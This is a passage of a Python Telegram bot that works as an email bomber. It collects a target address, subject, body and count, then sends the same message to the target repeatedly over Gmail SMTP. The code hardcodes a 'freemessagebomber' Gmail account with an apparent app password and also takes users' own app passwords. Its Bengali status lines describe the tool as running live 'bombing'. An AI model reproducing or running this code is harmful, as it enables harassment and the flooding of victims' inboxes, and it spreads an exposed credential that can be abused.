    markup.row(InlineKeyboardButton("🆓 Free Mail", callback_data="mail_free"), InlineKeyboardButton("🛠 Custom Mail", callback_data="mail_custom"))
    bot.send_message(message.chat.id, "যেকোনো একটি অপশন সিলেক্ট করুন:", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('mail_'))
def handle_mail_selection(call):
    chat_id = call.message.chat.id
    mail_type = call.data.split('_')[1]
    email_data[chat_id] = {}

    if mail_type == "free":  
        bot.send_message(chat_id, "⏳ Logging..... Please Wait,")  
        time.sleep(1)  
        bot.send_message(chat_id, "✅ Login Successful!")  
        email_data[chat_id]['email'] = "freemessagebomber@gmail.com"  
        email_data[chat_id]['pwd'] = "dkwu zjdt pzkv siup"  
        msg = bot.send_message(chat_id, "📧 Enter Target Email:")  
        bot.register_next_step_handler(msg, process_email_target)  
    elif mail_type == "custom":  
        msg = bot.send_message(chat_id, "📧 Enter Your Gmail:")  
        bot.register_next_step_handler(msg, process_custom_email)

def process_custom_email(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    email_data[chat_id]['email'] = message.text
    msg = bot.send_message(chat_id, "🔑 Enter Your App Password:")
    bot.register_next_step_handler(msg, process_custom_pwd)

def process_custom_pwd(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    email_data[chat_id]['pwd'] = message.text
    msg = bot.send_message(chat_id, "📧 Enter Target Email:")
    bot.register_next_step_handler(msg, process_email_target)

def process_email_target(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    email_data[chat_id]['target'] = message.text
    msg = bot.send_message(chat_id, "📝 Enter Subject:")
    bot.register_next_step_handler(msg, process_email_subject)

def process_email_subject(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    email_data[chat_id]['subject'] = message.text
    msg = bot.send_message(chat_id, "📄 Enter Your Message Body:")
    bot.register_next_step_handler(msg, process_email_body)

def process_email_body(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    email_data[chat_id]['body'] = message.text
    msg = bot.send_message(chat_id, "🔢 Enter Number of Emails (Amount):")
    bot.register_next_step_handler(msg, process_email_amount)

def process_email_amount(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    try:
        amount = int(message.text)
    except:
        return bot.send_message(chat_id, "❌ Amount must be a number.")

    data = email_data[chat_id]  
    email_body_full = f"From: {data['email']}\nTo: {data['target']}\nSubject: {data['subject']}\n\n{data['body']}"  

    bot.send_message(chat_id, "🚀 Sending Emails... Please wait.")  
    progress_msg = bot.send_message(chat_id, f"⏳ Sent: 0/{amount}")  

    try:  
        rocx = smtplib.SMTP('smtp.gmail.com', 587)  
        rocx.ehlo()  
        rocx.starttls()  
        rocx.login(data['email'], data['pwd'])  
        for i in range(amount):  
            rocx.sendmail(data['email'], data['target'], email_body_full)  
            bot.edit_message_text(f"⏳ Sent: {i+1}/{amount}", chat_id, progress_msg.message_id)  
            time.sleep(1)  
        bot.send_message(chat_id, "🎉 All emails sent successfully!")  
    except Exception as e:  
        bot.send_message(chat_id, f"❌ Error: {e}")  
    finally:  
        try:  
            rocx.quit()  
        except:  
            pass

if __name__ == "__main__":
    print("✅ বট সফলভাবে চালু হয়েছে...")
    print("🤖 Automation Thread বন্ধ রাখা হয়েছে (সরাসরি লাইভ মেইল এবং বোম্বিং হবে)")
    bot.polling(none_stop=True)